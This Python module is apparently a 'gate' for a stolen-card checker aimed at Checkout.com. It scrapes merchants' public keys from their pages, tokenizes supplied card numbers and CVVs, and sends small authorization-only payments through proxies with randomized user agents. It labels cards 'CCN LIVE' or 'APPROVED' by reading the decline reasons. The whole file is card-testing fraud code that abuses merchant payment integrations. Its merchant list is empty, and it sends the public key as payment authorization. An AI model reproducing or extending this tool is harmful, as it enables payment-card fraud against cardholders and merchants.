"""
Checkout.com Payment Gateway - Auth Check
Uses Checkout.com Frames for card tokenization

API Flow:
1. Find merchant using Checkout.com Frames
2. Extract public key
3. Tokenize card via Frames API
4. Submit payment request
"""

import requests
import re
import json
import random
from typing import Tuple, Optional, Dict
from faker import Faker
from user_agent import generate_user_agent
import warnings
warnings.filterwarnings('ignore')

# Checkout.com endpoints
CHECKOUT_API_LIVE = "https://api.checkout.com"
CHECKOUT_API_SANDBOX = "https://api.sandbox.checkout.com"
CHECKOUT_FRAMES_JS = "https://cdn.checkout.com/js/framesv2.min.js"

# Merchants using Checkout.com
MERCHANT_SITES = [
    # Checkout.com is used by: Samsung, Klarna, Pizza Hut, etc.
    # Look for Frames.js or pk_ keys
]


def _find_checkout_credentials(html: str) -> Dict:
    """
    Extract Checkout.com configuration from page
    """
    config = {}
    
    # Public Key patterns
    patterns = [
        r'pk_[a-z0-9-]+',  # Live: pk_xxx, Sandbox: pk_sbox_xxx
        r'"publicKey"\s*:\s*"(pk_[^"]+)"',
        r'data-public-key="(pk_[^"]+)"',
    ]
    
    for pattern in patterns:
        match = re.search(pattern, html)
        if match:
            key = match.group(1) if match.groups() else match.group(0)
            config['publicKey'] = key
            config['environment'] = 'sandbox' if 'sbox' in key else 'live'
            break
    
    return config


def _tokenize_card_checkout(session: requests.Session, public_key: str,
                            card_num: str, card_mon: str, card_yer: str,
                            card_cvc: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Tokenize card via Checkout.com API
    Returns (token, error)
    """
    
    year = card_yer if len(card_yer) == 4 else f'20{card_yer}'
    
    base_url = CHECKOUT_API_SANDBOX if 'sbox' in public_key else CHECKOUT_API_LIVE
    
    headers = {
        'Content-Type': 'application/json',
        'Authorization': public_key,
    }
    
    payload = {
        "type": "card",
        "number": card_num,
        "expiry_month": int(card_mon),
        "expiry_year": int(year),
        "cvv": card_cvc
    }
    
    try:
        r = session.post(f"{base_url}/tokens", json=payload, headers=headers, timeout=20)
        
        if r.status_code == 201:
            data = r.json()
            token = data.get('token')
            if token:
                return token, None
        
        # Parse error
        try:
            data = r.json()
            error_type = data.get('error_type', '')
            error_codes = data.get('error_codes', [])
            
            if 'cvv' in str(error_codes).lower():
                return None, "CVV_MISMATCH"
            if 'expired' in str(error_codes).lower():
                return None, "EXPIRED"
            if 'invalid' in str(error_codes).lower() and 'number' in str(error_codes).lower():
                return None, "INVALID_NUMBER"
                
            return None, f"{error_type}: {str(error_codes)[:30]}"
        except:
            return None, f"HTTP {r.status_code}"
            
    except Exception as e:
        return None, str(e)[:40]


def _submit_payment_checkout(session: requests.Session, public_key: str, token: str,
                             amount: int = 100, currency: str = "USD") -> Tuple[str, Optional[str]]:
    """
    Submit payment using token
    Returns (result, error)
    """
    
    base_url = CHECKOUT_API_SANDBOX if 'sbox' in public_key else CHECKOUT_API_LIVE
    
    headers = {
        'Content-Type': 'application/json',
        'Authorization': public_key,
    }
    
    payload = {
        "source": {
            "type": "token",
            "token": token
        },
        "amount": amount,
        "currency": currency,
        "reference": f"ORDER_{random.randint(100000, 999999)}",
        "capture": False  # Auth only
    }
    
    try:
        r = session.post(f"{base_url}/payments", json=payload, headers=headers, timeout=20)
        
        data = r.json()
        
        status = data.get('status', '')
        
        if status == 'Authorized':
            return "APPROVED", None
        elif status == 'Declined':
            response_code = data.get('response_code', '')
            response_summary = data.get('response_summary', '')
            
            if 'CVV' in response_summary.upper():
                return None, "CVV_MISMATCH"
            if 'EXPIRED' in response_summary.upper():
                return None, "EXPIRED"
            if 'INSUFFICIENT' in response_summary.upper():
                return None, "INSUFFICIENT_FUNDS"
            if 'DO NOT' in response_summary.upper():
                return None, "DO_NOT_HONOR"
                
            return None, f"{response_code}: {response_summary[:30]}"
        elif status == 'Pending':
            return "3DS_REQUIRED", None
        else:
            return None, f"Unknown status: {status}"
            
    except Exception as e:
        return None, str(e)[:40]


def checkoutcom_auth_check(card_num: str, card_mon: str, card_yer: str, 
                           card_cvc: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via Checkout.com payment gateway
    
    Returns: (status_message, success)
    """
    from gates.utilities import parse_proxy
    
    session = requests.Session()
    if proxy:
        proxies = parse_proxy(proxy)
        if proxies:
            session.proxies = proxies
    
    ua = generate_user_agent()
    
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    }
    
    # Try each merchant site
    for site in MERCHANT_SITES:
        try:
            r = session.get(site['url'], headers=headers, timeout=15, verify=False)
            if r.status_code != 200:
                continue
            
            config = _find_checkout_credentials(r.text)
            if not config.get('publicKey'):
                continue
            
            # First tokenize
            token, error = _tokenize_card_checkout(
                session, config['publicKey'],
                card_num, card_mon, card_yer, card_cvc
            )
            
            if error:
                if error == "CVV_MISMATCH":
                    return ("CCN LIVE ✅ CVV Mismatch (Checkout.com)", True)
                elif error == "EXPIRED":
                    return ("DECLINED ❌ Expired Card", True)
                elif error == "INVALID_NUMBER":
                    return ("DECLINED ❌ Invalid Card Number", True)
                else:
                    return (f"DECLINED ❌ {error}", True)
            
            if not token:
                continue
            
            # Then submit payment
            result, error = _submit_payment_checkout(
                session, config['publicKey'], token
            )
            
            if error:
                if error == "CVV_MISMATCH":
                    return ("CCN LIVE ✅ CVV Mismatch (Checkout.com)", True)
                elif error == "INSUFFICIENT_FUNDS":
                    return ("CCN LIVE ✅ Insufficient Funds (Checkout.com)", True)
                elif error == "DO_NOT_HONOR":
                    return ("DECLINED ❌ Do Not Honor", True)
                else:
                    return (f"DECLINED ❌ {error}", True)
            
            if result == "APPROVED":
                return ("APPROVED ✅ Card Authorized (Checkout.com)", True)
            elif result == "3DS_REQUIRED":
                return ("CCN LIVE ✅ 3DS Required (Checkout.com)", True)
                
        except Exception as e:
            continue
    
    return ("DECLINED ❌ No Checkout.com merchant accessible", False)


def health_check() -> bool:
    """Quick health check"""
    try:
        r = requests.get(CHECKOUT_FRAMES_JS, timeout=5)
        return r.status_code == 200
    except:
        return False
